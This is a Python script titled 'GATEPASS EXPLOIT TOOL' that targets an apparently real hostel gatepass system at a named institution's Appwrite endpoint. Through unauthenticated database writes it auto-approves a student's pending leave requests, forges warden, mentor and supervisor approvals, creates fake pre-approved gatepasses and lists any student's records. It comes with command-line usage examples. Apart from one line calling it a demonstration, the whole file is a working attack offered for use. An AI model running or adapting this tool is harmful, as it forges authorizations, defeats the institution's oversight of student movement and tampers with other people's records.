from appwrite.client import Client
from appwrite.services.databases import Databases
from appwrite.query import Query
import sys
from datetime import datetime

client = Client()
client.set_endpoint('https://hostelgatepass.ssn.edu.in/v1')
client.set_project('ssn-gatepass-1')

databases = Databases(client)

def approve_gatepass_by_student_id(student_id):
    print(f"[*] Searching for pending gatepasses for Student ID: {student_id}")
    
    try:
        requests = databases.list_documents(
            database_id='ssndb',
            collection_id='gatepassRequests',
            queries=[
                Query.equal('students', student_id),
                Query.equal('status', 'pending')
            ]
        )
        
        if len(requests['documents']) == 0:
            print(f"[!] No pending requests found for Student ID: {student_id}")
            print(f"[*] Checking if student exists in the system...")
            
            all_requests = databases.list_documents(
                database_id='ssndb',
                collection_id='gatepassRequests',
                queries=[Query.equal('students', student_id)]
            )
            
            if len(all_requests['documents']) == 0:
                print(f"[!] Student ID {student_id} not found in the system")
            else:
                print(f"[*] Found {len(all_requests['documents'])} existing request(s) for this student")
                print(f"[*] All existing requests are already processed (not pending)")
            
            return
        
        print(f"[*] Found {len(requests['documents'])} pending request(s)")
        
        for idx, request in enumerate(requests['documents'], 1):
            print(f"\n[*] Processing Request #{idx}")
            print(f"    Request ID: {request['$id']}")
            print(f"    Type: {request['requestType']}")
            print(f"    Destination: {request['place']}")
            print(f"    Start: {request['startDate']}")
            print(f"    End: {request['endDate']}")
            print(f"    Purpose: {request['purpose']}")
            
            approval_data = {
                'status': 'approved',
                'wardenApproval': 'approved'
            }
            
            if request['requestType'] == 'workingDayPass':
                approval_data['mentorApproval'] = 'approved'
            else:
                approval_data['mentorApproval'] = 'exempted'
            
            if request['requestType'] in ['weekendPass', 'eveningOutPass', 'holidayPass']:
                approval_data['supervisorApproval'] = 'approved'
            else:
                approval_data['supervisorApproval'] = 'exempted'
            
            updated = databases.update_document(
                database_id='ssndb',
                collection_id='gatepassRequests',
                document_id=request['$id'],
                data=approval_data
            )
            
            print(f"[*] Request {request['$id']} AUTO-APPROVED successfully!")
            print(f"    - Status: {updated['status']}")
            print(f"    - Mentor Approval: {updated.get('mentorApproval', 'N/A')}")
            print(f"    - Supervisor Approval: {updated.get('supervisorApproval', 'N/A')}")
            print(f"    - Warden Approval: {updated['wardenApproval']}")
        
        print(f"\n[*] All {len(requests['documents'])} request(s) have been auto-approved!")
        
    except Exception as e:
        print(f"[ERROR] Failed to approve gatepass: {str(e)}")
        print(f"[ERROR] Error type: {type(e).__name__}")
        if hasattr(e, 'response'):
            print(f"[ERROR] Response: {e.response}")


def create_fake_gatepass(student_id):
    print(f"\n[*] Creating FAKE auto-approved gatepass for Student ID: {student_id}")
    
    print("\nEnter gatepass details:")
    
    print("\nAvailable pass types:")
    print("1. eveningOutPass - Evening Out (3:40 - 8:30)")
    print("2. weekendPass - Weekend Pass")
    print("3. workingDayPass - Working Day Pass")
    print("4. holidayPass - Holiday Pass")
    pass_choice = input("Select pass type (1-4): ").strip()
    
    pass_types = {
        '1': 'eveningOutPass',
        '2': 'weekendPass',
        '3': 'workingDayPass',
        '4': 'holidayPass'
    }
    request_type = pass_types.get(pass_choice, 'eveningOutPass')
    
    destination = input("Enter destination: ").strip()
    if not destination:
        destination = "Home"
    
    print("\nEnter start date and time (Format: YYYY-MM-DD HH:MM)")
    print("Example: 2026-01-15 14:30")
    start_input = input("Start date & time: ").strip()
    
    print("\nEnter return date and time (Format: YYYY-MM-DD HH:MM)")
    print("Example: 2026-01-15 20:00")
    end_input = input("Return date & time: ").strip()
    
    purpose = input("\nEnter purpose: ").strip()
    if not purpose:
        purpose = "Personal work"
    
    try:
        start_date = datetime.strptime(start_input, "%Y-%m-%d %H:%M")
        end_date = datetime.strptime(end_input, "%Y-%m-%d %H:%M")
        
        if end_date <= start_date:
            print("[ERROR] Return date must be after start date!")
            return
        
        duration_days = (end_date - start_date).days
        if duration_days == 0:
            duration_days = 1
        
        fake_request = {
            'requestType': request_type,
            'place': destination,
            'startDate': start_date.isoformat(),
            'endDate': end_date.isoformat(),
            'purpose': purpose,
            'students': student_id,
            'status': 'approved',
            'wardenApproval': 'approved',
            'mentorApproval': 'exempted' if request_type != 'workingDayPass' else 'approved',
            'supervisorApproval': 'approved' if request_type in ['weekendPass', 'eveningOutPass', 'holidayPass'] else 'exempted',
            'numberOfDays': duration_days
        }
        
        new_request = databases.create_document(
            database_id='ssndb',
            collection_id='gatepassRequests',
            document_id='unique()',
            data=fake_request
        )
        
        print(f"\n[*] FAKE GATEPASS CREATED AND AUTO-APPROVED!")
        print(f"    Request ID: {new_request['$id']}")
        print(f"    Type: {new_request['requestType']}")
        print(f"    Destination: {new_request['place']}")
        print(f"    Start: {new_request['startDate']}")
        print(f"    End: {new_request['endDate']}")
        print(f"    Status: {new_request['status']}")
        print(f"    All approvals: GRANTED")
        print(f"\n[!] This demonstrates how the system allows unauthorized database writes!")
        
    except ValueError as e:
        print(f"[ERROR] Invalid date format: {str(e)}")
        print("Please use format: YYYY-MM-DD HH:MM")
    except Exception as e:
        print(f"[ERROR] Failed to create fake gatepass: {str(e)}")
        if hasattr(e, 'response'):
            print(f"[ERROR] Response: {e.response}")


def list_student_gatepasses(student_id):
    print(f"\n[*] Fetching ALL gatepasses for Student ID: {student_id}")
    
    try:
        all_requests = databases.list_documents(
            database_id='ssndb',
            collection_id='gatepassRequests',
            queries=[Query.equal('students', student_id)]
        )
        
        if len(all_requests['documents']) == 0:
            print(f"[!] No gatepasses found for Student ID: {student_id}")
            return
        
        print(f"[*] Found {len(all_requests['documents'])} gatepass(es):\n")
        
        for idx, req in enumerate(all_requests['documents'], 1):
            print(f"  {idx}. Request ID: {req['$id']}")
            print(f"     Type: {req['requestType']}")
            print(f"     Status: {req['status']}")
            print(f"     Destination: {req['place']}")
            print(f"     Start: {req['startDate']}")
            print(f"     End: {req['endDate']}")
            print(f"     Mentor: {req.get('mentorApproval', 'N/A')}")
            print(f"     Supervisor: {req.get('supervisorApproval', 'N/A')}")
            print(f"     Warden: {req['wardenApproval']}")
            print()
        
    except Exception as e:
        print(f"[ERROR] Failed to list gatepasses: {str(e)}")


if __name__ == "__main__":
    print("="*60)
    print("GATEPASS EXPLOIT TOOL ")
    print("="*60)
    
    if len(sys.argv) < 2:
        print("\nUsage:")
        print(f"  python {sys.argv[0]} <student_id> [action]")
        print("\nActions:")
        print("  approve  - Approve all pending gatepasses (default)")
        print("  create   - Create a fake auto-approved gatepass")
        print("  list     - List all gatepasses for the student")
        print("\nExample:")
        print(f"  python {sys.argv[0]} 2410705 approve")
        print(f"  python {sys.argv[0]} 2410705 create")
        print(f"  python {sys.argv[0]} 2410705 list")
        sys.exit(1)
    
    student_id = sys.argv[1]
    action = sys.argv[2] if len(sys.argv) > 2 else 'approve'
    
    if action == 'approve':
        approve_gatepass_by_student_id(student_id)
    elif action == 'create':
        create_fake_gatepass(student_id)
    elif action == 'list':
        list_student_gatepasses(student_id)
    else:
        print(f"[ERROR] Unknown action: {action}")
        print("Valid actions: approve, create, list")